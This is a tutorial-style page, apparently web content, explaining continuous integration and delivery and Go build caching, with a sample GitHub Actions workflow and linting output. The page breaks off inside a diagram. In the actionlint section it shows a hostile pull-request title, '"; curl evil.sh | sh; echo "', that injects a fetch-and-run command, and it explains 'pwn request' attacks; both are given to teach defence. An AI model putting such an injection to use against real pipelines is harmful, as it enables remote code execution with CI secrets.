CONTENT["ci-cd"] = `
<p class="tldr"><strong>TL;DR</strong>: <strong>Continuous integration</strong> means everyone merges small changes into one shared branch at least daily, and every merge is checked by an automated build and tests. <strong>Continuous delivery</strong> keeps that branch releasable at any moment, with a pipeline that can take any commit to production. <strong>Continuous deployment</strong> goes one step further: every change that passes goes live with no human click. Think of an assembly line with quality gates: small parts, checked on arrival, always ready to ship.</p>

<h2>The problem it solves</h2>
<p>Without CI, people work on their own branches for weeks. Then "integration day" arrives: hundreds of conflicting lines, tests nobody has run in a month, and a release that slips while the team works out which change broke what. Deploys are rare, manual and scary, so they get rarer, and each one carries more risk.</p>
<p>CI/CD turns that around. Integrate in small steps so conflicts stay small. Let a machine run the same checks on every change. Make the path to production a script, not a wiki page. The goal is fast, honest feedback: learn that a change is broken within minutes, while you still remember what you changed.</p>

<h2>How it works</h2>
<p>Martin Fowler defines CI as team members merging their work with their colleagues' "at least daily", with each integration verified by an automated build that includes tests. Continuous delivery is the discipline of building software "in such a way that the software can be released to production at any time". Continuous deployment means every change that passes the pipeline goes to production automatically, and it requires continuous delivery first. The three terms are layers of the same pipeline:</p>
<figure class="diagram">
<svg viewBox="0 0 780 300" role="img" aria-label="Pipeline stages: commit, build, test, scan, package, deploy, verify. Continuous integration covers commit to package. Continuous delivery covers the whole pipeline with a manual approval before production. Continuous deployment covers the whole pipeline with no manual step.">
  <defs><marker id="arr-cicd-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="12" y="30" class="title">one pipeline, defined as code, run on every change</text>
  <rect class="box accent" x="12" y="50" width="96" height="60" rx="8"/>
  <text x="60" y="76" text-anchor="middle" class="title">commit</text>
  <text x="60" y="95" text-anchor="middle" class="small">push / PR</text>
  <rect class="box accent" x="123" y="50" width="96" height="60" rx="8"/>
  <text x="171" y="76" text-anchor="middle" class="title">build</text>
  <text x="171" y="95" text-anchor="middle" class="small">go build</text>
  <path class="line" d="M108 80 H122" marker-end="url(#arr-cicd-1)"/>
  <rect class="box accent" x="234" y="50" width="96" height="60" rx="8"/>
  <text x="282" y="76" text-anchor="middle" class="title">test</text>
  <text x="282" y="95" text-anchor="middle" class="small">vet, -race</text>
  <path class="line" d="M219 80 H233" marker-end="url(#arr-cicd-1)"/>
  <rect class="box accent" x="345" y="50" width="96" height="60" rx="8"/>
  <text x="393" y="76" text-anchor="middle" class="title">scan</text>
  <text x="393" y="95" text-anchor="middle" class="small">lint, vulns</text>
  <path class="line" d="M330 80 H344" marker-end="url(#arr-cicd-1)"/>
  <rect class="box accent" x="456" y="50" width="96" height="60" rx="8"/>
  <text x="504" y="76" text-anchor="middle" class="title">package</text>
  <text x="504" y="95" text-anchor="middle" class="small">image@digest</text>
  <path class="line" d="M441 80 H455" marker-end="url(#arr-cicd-1)"/>
  <rect class="box ok" x="567" y="50" width="96" height="60" rx="8"/>
  <text x="615" y="76" text-anchor="middle" class="title">deploy</text>
  <text x="615" y="95" text-anchor="middle" class="small">staging, prod</text>
  <path class="line" d="M552 80 H566" marker-end="url(#arr-cicd-1)"/>
  <rect class="box ok" x="678" y="50" width="96" height="60" rx="8"/>
  <text x="726" y="76" text-anchor="middle" class="title">verify</text>
  <text x="726" y="95" text-anchor="middle" class="small">smoke, SLOs</text>
  <path class="line" d="M663 80 H677" marker-end="url(#arr-cicd-1)"/>
  <rect class="box accent" x="12" y="140" width="540" height="34" rx="6"/>
  <text x="282" y="162" text-anchor="middle">continuous integration: every merge is built and tested</text>
  <rect class="box" x="12" y="188" width="762" height="34" rx="6"/>
  <text x="290" y="210" text-anchor="middle">continuous delivery: always releasable</text>
  <rect class="box bad" x="573" y="192" width="80" height="26" rx="13"/>
  <text x="613" y="209" text-anchor="middle" class="small">human: go?</text>
  <rect class="box ok" x="12" y="236" width="762" height="34" rx="6"/>
  <text x="390" y="258" text-anchor="middle">continuous deployment: every passing change goes live, no button</text>
  <text x="390" y="292" text-anchor="middle" class="small">a red stage stops the line: nothing after it runs, and the author hears about it in minutes</text>
</svg>
<figcaption>The same stages serve all three practices. The only difference between delivery and deployment is whether a person decides when production gets the change.</figcaption>
</figure>

<p><strong>Stages.</strong> A typical pipeline for a Go service, cheap and likely-to-fail checks first; independent jobs run in parallel:</p>
<ul>
  <li><strong>Build</strong>: compile, so syntax and type errors fail first and fastest.</li>
  <li><strong>Test</strong>: <code>go vet</code>, unit tests with the race detector, then integration tests.</li>
  <li><strong>Scan</strong>: linters, a vulnerability check on dependencies (see <a href="#dependency-hell">dependency hell</a>), secret scanning.</li>
  <li><strong>Package</strong>: build a container image (<a href="#docker">Docker</a>) and push it, identified by its immutable digest.</li>
  <li><strong>Deploy</strong>: roll it out to staging, then to production, using a safe strategy such as <a href="#rolling-deployments">rolling</a>, <a href="#canary-releases">canary</a> or <a href="#blue-green-deployment">blue-green</a>.</li>
  <li><strong>Verify</strong>: smoke tests and a watch on error rate and latency against your <a href="#slos">SLOs</a>, with a planned <a href="#rollbacks">rollback</a> if they go bad.</li>
</ul>

<p><strong>Pipeline as code.</strong> The pipeline lives in the repository (<code>.github/workflows/*.yml</code>, <code>.gitlab-ci.yml</code>, a <code>Jenkinsfile</code>). It is reviewed, versioned and rolled back like any other code, and a pipeline change is tested by the pipeline itself on its pull request. Click-configured jobs drift, and nobody can tell who changed them or why.</p>

<p><strong>Required checks and branch protection.</strong> CI only helps if a red build actually blocks the merge. On the main branch, require pull requests, require the CI checks to pass, and block force pushes. Then "main is green" becomes a guarantee, not a hope, and anyone can deploy from it.</p>

<h3>Build once, promote the same artifact</h3>
<p>Build the artifact <strong>once</strong>, on the commit that passed the tests, and move <em>that exact artifact</em> through every environment. Only configuration changes between environments: env vars, secrets, replica counts. If you rebuild for production you ship bytes that were never tested: a base image tag moved, a dependency resolved differently, or a build flag differed.</p>
<figure class="diagram">
<svg viewBox="0 0 780 270" role="img" aria-label="Build once: CI builds image greeter at digest sha256:5a00 once, pushes it to the registry, and the same digest is deployed to dev, staging and prod with different config. Anti-pattern: rebuilding per environment produces three different artifacts.">
  <defs><marker id="arr-cicd-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box accent" x="20" y="60" width="150" height="70" rx="8"/>
  <text x="95" y="86" text-anchor="middle" class="title">CI build</text>
  <text x="95" y="106" text-anchor="middle" class="small">commit 3f9c2e1</text><text x="95" y="121" text-anchor="middle" class="small">tests green</text>
  <path class="line" d="M170 95 H236" marker-end="url(#arr-cicd-2)"/>
  <text x="203" y="86" text-anchor="middle" class="small">push</text>
  <rect class="box" x="238" y="55" width="200" height="80" rx="8"/>
  <text x="338" y="82" text-anchor="middle" class="title">registry</text>
  <text x="338" y="102" text-anchor="middle" class="small">greeter@sha256:5a00…</text>
  <text x="338" y="120" text-anchor="middle" class="small">immutable, built once</text>
  <path class="line" d="M438 80 L548 42" marker-end="url(#arr-cicd-2)"/>
  <path class="line" d="M438 95 H548" marker-end="url(#arr-cicd-2)"/>
  <path class="line" d="M438 110 L548 148" marker-end="url(#arr-cicd-2)"/>
  <rect class="box ok" x="550" y="20" width="210" height="44" rx="8"/>
  <text x="655" y="38" text-anchor="middle">dev</text><text x="655" y="55" text-anchor="middle" class="small">same digest + dev config</text>
  <rect class="box ok" x="550" y="73" width="210" height="44" rx="8"/>
  <text x="655" y="91" text-anchor="middle">staging</text><text x="655" y="108" text-anchor="middle" class="small">same digest + staging config</text>
  <rect class="box ok" x="550" y="126" width="210" height="44" rx="8"/>
  <text x="655" y="144" text-anchor="middle">prod</text><text x="655" y="161" text-anchor="middle" class="small">same digest + prod config</text>
  <rect class="box bad" x="20" y="200" width="740" height="52" rx="8"/>
  <text x="390" y="222" text-anchor="middle" class="title">anti-pattern: rebuild per environment</text>
  <text x="390" y="241" text-anchor="middle" class="small">three builds = three artifacts; production runs bytes no test ever touched (moved base tag, new dependency, other flags)</text>
</svg>
<figcaption>Promote by digest, not by rebuilding. The digest is also what you roll back to.</figcaption>
</figure>

<h3>Trunk-based development</h3>
<p>CI works best with <strong>trunk-based development</strong>: everyone commits to one branch (the trunk, <code>main</code>), either directly or through short-lived branches that a single developer opens for review and merges within a day or so. Unfinished features hide behind <a href="#feature-flags">feature flags</a> instead of living on a branch. Long-lived feature branches are the opposite: they delay integration, so conflicts grow and tests run against code that no longer matches main.</p>
<figure class="diagram">
<svg viewBox="0 0 780 290" role="img" aria-label="Top: trunk-based development, with many small branches merging into main within hours, each merge checked by CI. Bottom: a long-lived feature branch diverges for three weeks while main moves on, then a big painful merge with many conflicts.">
  <defs><marker id="arr-cicd-3" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="20" y="28" class="title">trunk-based: small, frequent merges</text>
  <path class="line ok" d="M60 70 H760"/>
  <text x="20" y="74" class="small">main</text>
  <path class="line accent" d="M90 70 C100 100 140 100 150 72" marker-end="url(#arr-cicd-3)"/>
  <path class="line accent" d="M200 70 C210 100 250 100 260 72" marker-end="url(#arr-cicd-3)"/>
  <path class="line accent" d="M310 70 C320 100 360 100 370 72" marker-end="url(#arr-cicd-3)"/>
  <path class="line accent" d="M420 70 C430 100 470 100 480 72" marker-end="url(#arr-cicd-3)"/>
  <path class="line accent" d="M530 70 C540 100 580 100 590 72" marker-end="url(#arr-cicd-3)"/>
  <path class="line accent" d="M640 70 C650 100 690 100 700 72" marker-end="url(#arr-cicd-3)"/>
  <text x="400" y="118" text-anchor="middle" class="small">each branch lives hours, touches a few files, merges green; main is always releasable</text>
  <text x="20" y="160" class="title">long-lived feature branch</text>
  <path class="line ok" d="M60 200 H760"/>
  <text x="20" y="204" class="small">main</text>
  <path class="line bad" d="M90 200 C110 250 140 250 170 250 H620 C650 250 670 240 680 204" marker-end="url(#arr-cicd-3)"/>
  <text x="380" y="268" text-anchor="middle" class="small">feature/big-rewrite: 3 weeks, 60 files, CI runs against a stale base</text>
  <rect class="box bad" x="600" y="146" width="160" height="34" rx="6"/>
  <text x="680" y="167" text-anchor="middle" class="small">merge day: conflicts</text>
  <text x="380" y="190" text-anchor="middle" class="small">main keeps moving: 40 other merges</text>
</svg>
<figcaption>Integration pain grows with the time between merges. Trunk-based development keeps that time short, which is the whole point of CI.</figcaption>
</figure>

<p><strong>Fast feedback.</strong> Fowler's article cites the XP guideline of a ten-minute build. That is a good target for the checks that gate a merge. Slow suites (long end-to-end tests) can run after merge or on a schedule, as long as a failure still stops the line. Caching dependencies and build outputs is usually the cheapest speed-up (<a href="#build-caching">build caching</a>), then parallel jobs, then splitting tests across machines.</p>

<p><strong>Measuring it: DORA metrics.</strong> The DORA research program tracks software delivery performance with a few metrics. <em>Throughput</em>: change lead time (commit to running in production), deployment frequency, and failed deployment recovery time. <em>Instability</em>: change fail rate (the share of deployments that need an urgent fix such as a rollback or hotfix) and deployment rework rate (the share of deployments that are unplanned and caused by a production incident). DORA's finding is that speed and stability go together: teams that deploy small changes often also fail less and recover faster.</p>

<h3>CI/CD systems</h3>
<table>
  <tr><th>System</th><th>Pipeline defined in</th><th>Runs on</th><th>Good fit</th></tr>
  <tr><td><strong>GitHub Actions</strong></td><td><code>.github/workflows/*.yml</code>; reusable actions from a marketplace</td><td>GitHub-hosted or self-hosted runners</td><td>Code already on GitHub; OIDC to clouds built in</td></tr>
  <tr><td><strong>GitLab CI/CD</strong></td><td><code>.gitlab-ci.yml</code>: stages, jobs, includes</td><td>GitLab.com runners or self-hosted GitLab Runner</td><td>Code on GitLab; one tool for repo, CI, registry, environments</td></tr>
  <tr><td><strong>Jenkins</strong></td><td><code>Jenkinsfile</code> (Groovy-based pipeline DSL)</td><td>Your own controller and agents</td><td>Full control, on-prem, huge plugin ecosystem; you operate and patch it</td></tr>
  <tr><td><strong>CircleCI</strong></td><td><code>.circleci/config.yml</code>, reusable "orbs"</td><td>Hosted (cloud) or self-hosted runners</td><td>Hosted CI with strong caching and parallel test splitting</td></tr>
  <tr><td><strong>Buildkite</strong></td><td><code>pipeline.yml</code>, can be generated at runtime</td><td>Hosted control plane, agents on your machines</td><td>Large monorepos and fleets that want their own compute</td></tr>
  <tr><td><strong>Argo CD / Flux</strong></td><td>Kubernetes manifests in a Git repo</td><td>Inside the cluster (pull-based)</td><td>The CD half only: the cluster pulls the desired state from Git (GitOps); CI just updates the image digest in Git. See <a href="#real-world-infrastructure-stack">the infrastructure stack</a></td></tr>
</table>
<p>Push-based CD (CI runs <code>kubectl</code> or <code>helm</code>) is simpler to start; pull-based GitOps keeps cluster credentials out of CI and corrects drift.</p>

<h2>Example</h2>
<p>A tiny Go service, <code>greeter</code>, and a GitHub Actions workflow for it. The service has a health endpoint and one route (imports omitted); its test starts <code>newMux()</code> in-process with <code>httptest.NewServer</code> and checks that <code>/hello/ada</code> returns <code>hello, ada (dev)</code>.</p>
<pre><code>// version is set at build time: -ldflags "-X main.version=$GITHUB_SHA".
var version = "dev"

func newMux() *http.ServeMux {
	mux := http.NewServeMux()
	mux.HandleFunc("GET /healthz", func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte("ok"))
	})
	mux.HandleFunc("GET /hello/{name}", func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("hello, " + r.PathValue("name") + " (" + version + ")"))
	})
	return mux
}

func main() {
	log.Fatal(http.ListenAndServe(":8080", newMux()))
}</code></pre>
<p>The Dockerfile is a standard multi-stage build to a distroless image (see <a href="#docker">Docker</a>), taking the commit SHA as a <code>VERSION</code> build arg.</p>
<p><strong>The workflow.</strong> Three jobs: <code>test</code> on every push and PR; <code>image</code> after it, pushing only from <code>main</code>; <code>deploy-staging</code> on <code>main</code>, using OIDC instead of stored cloud keys. Points to notice: workflow-wide <code>permissions: contents: read</code>, with each job asking for more only where it needs it; <code>concurrency</code> cancels superseded PR runs but never a <code>main</code> run; the deploy uses the image <em>digest</em> produced by the <code>image</code> job (build once, promote); and the digest reaches the shell through <code>env</code>, not by pasting <code>&#36;{{ }}</code> into the script.</p>
<pre><code>name: ci

on:
  push:
    branches: [main]
  pull_request:

# Least privilege by default; jobs ask for more only when they need it.
permissions:
  contents: read

# A new push to the same PR cancels the old run; main runs always finish.
concurrency:
  group: ci-&#36;{{ github.ref }}
  cancel-in-progress: &#36;{{ github.ref != 'refs/heads/main' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-go@v7 # caches modules + build outputs by default
        with:
          go-version-file: go.mod
      - run: go vet ./...
      - run: go test -race ./...
      - run: CGO_ENABLED=0 go build -trimpath -o bin/greeter .

  image:
    needs: test
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write # push to ghcr.io with the job's short-lived GITHUB_TOKEN
    outputs:
      digest: &#36;{{ steps.build.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: docker/setup-buildx-action@v4
      - if: github.event_name == 'push'
        uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: &#36;{{ github.actor }}
          password: &#36;{{ secrets.GITHUB_TOKEN }}
      - id: build
        uses: docker/build-push-action@v7
        with:
          context: .
          build-args: VERSION=&#36;{{ github.sha }}
          push: &#36;{{ github.event_name == 'push' }}
          tags: ghcr.io/&#36;{{ github.repository }}:&#36;{{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  deploy-staging:
    if: github.event_name == 'push'
    needs: image
    runs-on: ubuntu-latest
    environment: staging
    permissions:
      contents: read
      id-token: write # OIDC: trade a signed job token for short-lived cloud credentials
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/example-ci-deployer
          aws-region: eu-west-1
      # Same image digest that CI tested: build once, promote by digest.
      - run: ./deploy.sh staging "ghcr.io/&#36;{REPO}@&#36;{DIGEST}"
        env:
          REPO: &#36;{{ github.repository }}
          DIGEST: &#36;{{ needs.image.outputs.digest }}</code></pre>
<p>(<code>deploy.sh</code> is the team's own deploy script, not shown. The role ARN uses AWS's documentation account id.)</p>

<p><strong>Lint it before you push.</strong> <a href="https://github.com/rhysd/actionlint">actionlint</a> type-checks workflow files: expressions, <code>needs</code> graphs, action inputs, and script injection. An earlier draft of this workflow had two bugs:</p>
<pre><code>  test:
    steps:
      # …checkout, setup-go as above…
      - run: echo "Testing &#36;{{ github.event.pull_request.title }}"
      - run: go vet ./...
  image:
    needs: tests</code></pre>
<pre><code>$ go run github.com/rhysd/actionlint/cmd/actionlint@v1.7.12 .github/workflows/ci.yml
.github/workflows/ci.yml:26:32: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
   |
26 |       - run: echo "Testing &#36;{{ github.event.pull_request.title }}"
   |                                ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
.github/workflows/ci.yml:31:3: job "image" needs job "tests" which does not exist in this workflow [job-needs]
   |
31 |   image:
   |   ^~~~~~
exit status 1</code></pre>
<p>The first is a real security hole: a PR title is attacker-controlled, and <code>&#36;{{ }}</code> is pasted into the shell script <em>before</em> it runs, so a title like <code>"; curl evil.sh | sh; echo "</code> becomes code. The second would only fail on GitHub, after a push and a wait. The fixed workflow above is clean:</p>
<pre><code>$ go run github.com/rhysd/actionlint/cmd/actionlint@v1.7.12 -verbose .github/workflows/ci.yml
verbose: Found 0 parse errors in 0 ms for .github/workflows/ci.yml
verbose: Found total 0 errors in 0 ms for .github/workflows/ci.yml
exit 0</code></pre>

<p><strong>Run the same steps locally.</strong> The pipeline is just commands, so you can run them yourself. One laptop run with empty Go caches, like a fresh runner (the Docker step reused base layers from an earlier build), then the same Go commands with warm caches:</p>
<pre><code># fresh, empty GOCACHE and GOMODCACHE, like a new CI runner
$ go vet ./...
real 3.9s

$ go test -race ./...
ok  	example.com/greeter	1.136s
real 7.6s

$ CGO_ENABLED=0 go build -trimpath -o bin/greeter .
real 3.6s

$ docker build -q --label swe-concepts=cicd-a --build-arg VERSION=3f9c2e1 -t swe-cicd-a/greeter:3f9c2e1 .
sha256:5a00aea18cd6b5db18727da956e2a2ba0c1b8432dd5d1599bff832e5a92b3f42
real 2.2s

$ curl -s localhost:18080/hello/ada
hello, ada (3f9c2e1)

$ docker images swe-cicd-a/greeter
swe-cicd-a/greeter:3f9c2e1  19.2MB</code></pre>
<pre><code># same commands again, caches now warm
$ go vet ./...
real 0.1s

$ go test -race ./...
ok  	example.com/greeter	(cached)
real 0.1s

$ CGO_ENABLED=0 go build -trimpath -o bin/greeter .
real 0.0s</code></pre>
<p>About 15 s cold versus well under a second warm: most of a cold Go pipeline is compiling the standard library and dependencies into an empty cache. That is what <code>setup-go</code>'s built-in cache saves on every run. Note that <code>go test -race</code> results are cached too; the race flag changes the test binary, not cacheability.</p>

<p><strong>Real-world scenario (hypothetical).</strong> A team of 12 has a 40-minute pipeline and long-lived branches, so each weekly deploy carries about 30 changes and a failure could be any of them. They move to trunk-based development with flags, cache modules and build outputs, and move the slow end-to-end suite after merge. Merge-gating checks drop to about 8 minutes; deploys become several a day with a few changes each, so a bad deploy points at one small diff.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Flaky tests.</strong> A test that fails 1 time in 50 teaches everyone to press "re-run", and then real failures get re-run too. Track flakes, quarantine them with an owner and a deadline, and fix the cause (time, ordering, shared state, real network).</li>
  <li><strong>40-minute pipelines.</strong> People stop waiting, batch changes and context-switch; feedback arrives after they have moved on. Cache, parallelize, move slow suites out of the merge gate, and treat pipeline time as a metric you watch.</li>
  <li><strong>Rebuilding per environment.</strong> Production then runs an artifact no test ever saw. Build once, promote by digest, and inject only config per environment.</li>
  <li><strong>Long-lived cloud keys in CI secrets.</strong> A static access key in the CI secret store is a permanent credential that leaks through logs, forks or a compromised action. Use OIDC: the job requests a signed token (<code>id-token: write</code>) and exchanges it for short-lived credentials scoped to that repo and branch. See <a href="#secrets-management">secrets management</a> and <a href="#iam">IAM</a>.</li>
  <li><strong><code>pull_request_target</code> misuse.</strong> This trigger runs in the base repository's context with secrets and a write token. Checking out and building the PR's code under it lets any fork run code with those secrets (GitHub Security Lab calls these "pwn requests"). Use <code>pull_request</code> for untrusted code, and never paste untrusted <code>&#36;{{ }}</code> values into <code>run:</code> scripts.</li>
  <li><strong>Unpinned third-party actions.</strong> <code>uses: some/action@v1</code> runs whatever that tag points to today. For actions outside your organization, pin a full commit SHA and let Dependabot or Renovate bump it.</li>
  <li><strong>Manual steps.</strong> "Then SSH in and run the migration" is the step that gets skipped at 2 am. Every step to production should be in the pipeline, including <a href="#database-migrations">migrations</a> and the rollback path.</li>
</ul>
<div class="callout warn"><strong>CI holds the keys to production.</strong> Anyone who can change a workflow, an action it uses, or code it runs with secrets can deploy anything. Least-privilege <code>permissions</code>, OIDC, protected branches and pinned actions are not optional.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>CI: integrate small changes into one trunk at least daily, each verified automatically. Delivery: always releasable. Deployment: every green change goes live.</li>
  <li>Make red builds block merges, and keep the gating checks to minutes; caching took this pipeline from about 15 s cold to under 1 s warm.</li>
  <li>Build once and promote the same digest through every environment; only config differs.</li>
  <li>Treat the pipeline as code and as an attack surface: lint it, least privilege, OIDC instead of stored keys.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#build-caching">Build Caching</a> · <a href="#feature-flags">Feature Flags</a> · <a href="#canary-releases">Canary Releases</a> · <a href="#rollbacks">Rollbacks</a> · <a href="#secrets-management">Secrets Management</a> · <a href="#real-world-release-pipeline">Real-World Release Pipeline</a></p>
`;
CONTENT["build-caching"] = `
<p class="tldr"><strong>TL;DR</strong>: Most of a build repeats work that was done before: downloading the same modules, compiling the same packages, running tests whose inputs did not change. A build cache stores those results under a <strong>key</strong> computed from their inputs and reuses them when the key matches. Like a chef's mise en place: chop once, reuse all day, and throw it out when the ingredients change. The hard parts are choosing the key, keeping untrusted code from writing to the cache, and making sure the cache is cheaper than the work it saves.</p>

<h2>The problem it solves</h2>
<p>A fresh CI runner starts with nothing. Every run downloads every dependency, compiles the standard library and every package, rebuilds every Docker layer, and reruns every test, even if the commit changed one line in one file. On the small Go service from the <a href="#ci-cd">CI/CD</a> page that is 15 s cold versus 0.2 s warm; on a real monorepo it is the difference between a 4-minute and a 40-minute pipeline. Slow pipelines mean batched changes, slower feedback and more expensive runners.</p>

<h2>How it works</h2>
<p><strong>What is cacheable.</strong> Anything that is a pure function of its inputs:</p>
<ul>
  <li><strong>Dependencies</strong>: downloaded modules or packages, keyed by the lockfile (<code>go.sum</code>, <code>package-lock.json</code>).</li>
  <li><strong>Compile outputs</strong>: compiled packages or object files, keyed by source, compiler version and flags.</li>
  <li><strong>Image layers</strong>: each Dockerfile step, keyed by the instruction and the files it copies (see <a href="#docker">Docker</a> for layer ordering and cache mounts).</li>
  <li><strong>Test results</strong>: a passing result can be reused if the test binary and everything it read are identical.</li>
</ul>
<p><strong>The cache key</strong> is a hash of every input that can change the output. Hit: restore the stored output and skip the work. Miss: do the work, then save the output under that key. CI caches add <strong>restore keys</strong>, a fallback list of key prefixes: if the exact key misses, restore the newest entry that starts with a prefix, so you begin from "mostly right" and only redo the difference.</p>
<figure class="diagram">
<svg viewBox="0 0 780 330" role="img" aria-label="Inputs (OS, arch, go.sum hash, commit) are hashed into a cache key. Exact hit: restore and skip the work. Miss: try restore-keys prefixes; a partial hit restores the newest matching entry and redoes only what changed; a full miss starts cold. After the job, a trusted run saves a new entry under the exact key.">
  <defs><marker id="arr-bc-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="20" y="30" width="190" height="96" rx="8"/>
  <text x="115" y="52" text-anchor="middle" class="title">inputs</text>
  <text x="115" y="72" text-anchor="middle" class="small">runner OS + arch</text>
  <text x="115" y="88" text-anchor="middle" class="small">hash of go.sum</text>
  <text x="115" y="104" text-anchor="middle" class="small">commit SHA (newest wins)</text>
  <path class="line" d="M210 78 H258" marker-end="url(#arr-bc-1)"/>
  <rect class="box accent" x="260" y="44" width="230" height="68" rx="8"/>
  <text x="375" y="68" text-anchor="middle" class="title">cache key</text>
  <text x="375" y="90" text-anchor="middle" class="small">go-Linux-X64-9c1e…-3f9c2e1</text>
  <path class="line" d="M490 78 H558" marker-end="url(#arr-bc-1)"/>
  <rect class="box ok" x="560" y="30" width="200" height="96" rx="8"/>
  <text x="660" y="54" text-anchor="middle" class="title">exact hit</text>
  <text x="660" y="76" text-anchor="middle" class="small">restore, skip the work</text>
  <text x="660" y="94" text-anchor="middle" class="small">(no save: entries are</text>
  <text x="660" y="110" text-anchor="middle" class="small">immutable once written)</text>
  <path class="line bad dashed" d="M375 112 V158" marker-end="url(#arr-bc-1)"/>
  <text x="385" y="140" class="small">miss</text>
  <rect class="box" x="260" y="160" width="230" height="68" rx="8"/>
  <text x="375" y="184" text-anchor="middle" class="title">restore-keys</text>
  <text x="375" y="204" text-anchor="middle" class="small">prefixes, in order; newest match</text>
  <path class="line" d="M490 194 H558" marker-end="url(#arr-bc-1)"/>
  <rect class="box accent" x="560" y="160" width="200" height="68" rx="8"/>
  <text x="660" y="184" text-anchor="middle" class="title">partial hit</text>
  <text x="660" y="204" text-anchor="middle" class="small">restore, redo only the diff</text>
  <path class="line" d="M260 194 H212" marker-end="url(#arr-bc-1)"/>
  <rect class="box bad" x="20" y="160" width="190" height="68" rx="8"/>
  <text x="115" y="184" text-anchor="middle" class="title">full miss</text>
  <text x="115" y="204" text-anchor="middle" class="small">cold build, full price</text>
  <path class="line" d="M115 228 V262" marker-end="url(#arr-bc-1)"/>
  <path class="line" d="M660 228 V262" marker-end="url(#arr-bc-1)"/>
  <rect class="box ok" x="20" y="264" width="740" height="50" rx="8"/>
  <text x="390" y="285" text-anchor="middle" class="title">after the job: save under the exact key</text>
  <text x="390" y="303" text-anchor="middle" class="small">only from trusted runs (pushes to main), so PR code can never write what main will restore</text>
</svg>
<figcaption>The key decides correctness (a wrong hit ships stale output); restore-keys decide how often you start warm.</figcaption>
</figure>

<h3>Go's two caches</h3>
<p>Go has caching built in, so CI only needs to keep two directories between runs:</p>
<ul>
  <li><strong><code>GOMODCACHE</code></strong> (default <code>$GOPATH/pkg/mod</code>): downloaded, checksum-verified module source. Files are read-only, which is why <code>rm -rf</code> on it fails; use <code>go clean -modcache</code>.</li>
  <li><strong><code>GOCACHE</code></strong> (default: <code>go-build</code> under the OS user cache dir; <code>go env GOCACHE</code> prints it): compiled packages, keyed by a hash of source, dependencies, compiler and flags, plus cached test results. <code>go help cache</code> says it "correctly accounts for changes to Go source files, compilers, compiler options", so you should never need to clean it. The exception: it does not detect changes to C libraries used through cgo. Go deletes entries that have not been used recently.</li>
</ul>
<p><strong>Test result caching.</strong> In package-list mode (<code>go test ./...</code>), a passing package prints <code>(cached)</code> instead of running when the test binary is identical and every flag is in the cacheable set (<code>-run</code>, <code>-v</code>, <code>-short</code>, <code>-timeout</code>, <code>-cpu</code>, <code>-parallel</code>, <code>-failfast</code>, <code>-skip</code>, <code>-coverprofile</code> and a few more). Tests that open files inside the module or read environment variables only match when those files and variables are unchanged. Any other test flag disables caching; <code>-count=1</code> is the idiomatic way to do it on purpose.</p>
<figure class="diagram">
<svg viewBox="0 0 780 250" role="img" aria-label="Go test cache key: the test binary hash, the cacheable flags, env vars the test read, and files in the module the test opened. Changing any of these reruns the test; changing a comment that does not change the binary does not.">
  <defs><marker id="arr-bc-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="20" y="20" width="170" height="54" rx="8"/>
  <text x="105" y="43" text-anchor="middle">test binary hash</text><text x="105" y="61" text-anchor="middle" class="small">code + deps + build flags</text>
  <rect class="box" x="20" y="84" width="170" height="54" rx="8"/>
  <text x="105" y="107" text-anchor="middle">cacheable flags</text><text x="105" y="125" text-anchor="middle" class="small">-run, -v, -short, …</text>
  <rect class="box" x="20" y="148" width="170" height="54" rx="8"/>
  <text x="105" y="171" text-anchor="middle">env vars it read</text><text x="105" y="189" text-anchor="middle" class="small">os.Getenv, LookupEnv</text>
  <rect class="box" x="20" y="212" width="170" height="30" rx="8"/>
  <text x="105" y="232" text-anchor="middle">files it opened</text>
  <path class="line" d="M190 47 L298 118" marker-end="url(#arr-bc-2)"/>
  <path class="line" d="M190 111 L298 124" marker-end="url(#arr-bc-2)"/>
  <path class="line" d="M190 175 L298 132" marker-end="url(#arr-bc-2)"/>
  <path class="line" d="M190 227 L298 138" marker-end="url(#arr-bc-2)"/>
  <ellipse class="box accent" cx="380" cy="128" rx="80" ry="34"/>
  <text x="380" y="125" text-anchor="middle" class="title">test cache key</text>
  <text x="380" y="143" text-anchor="middle" class="small">all equal → (cached)</text>
  <path class="line" d="M460 128 H498" marker-end="url(#arr-bc-2)"/>
  <rect class="box ok" x="500" y="20" width="260" height="46" rx="8"/>
  <text x="630" y="40" text-anchor="middle">comment-only edit: still (cached)</text><text x="630" y="57" text-anchor="middle" class="small">same compiled test binary</text>
  <rect class="box bad" x="500" y="76" width="260" height="46" rx="8"/>
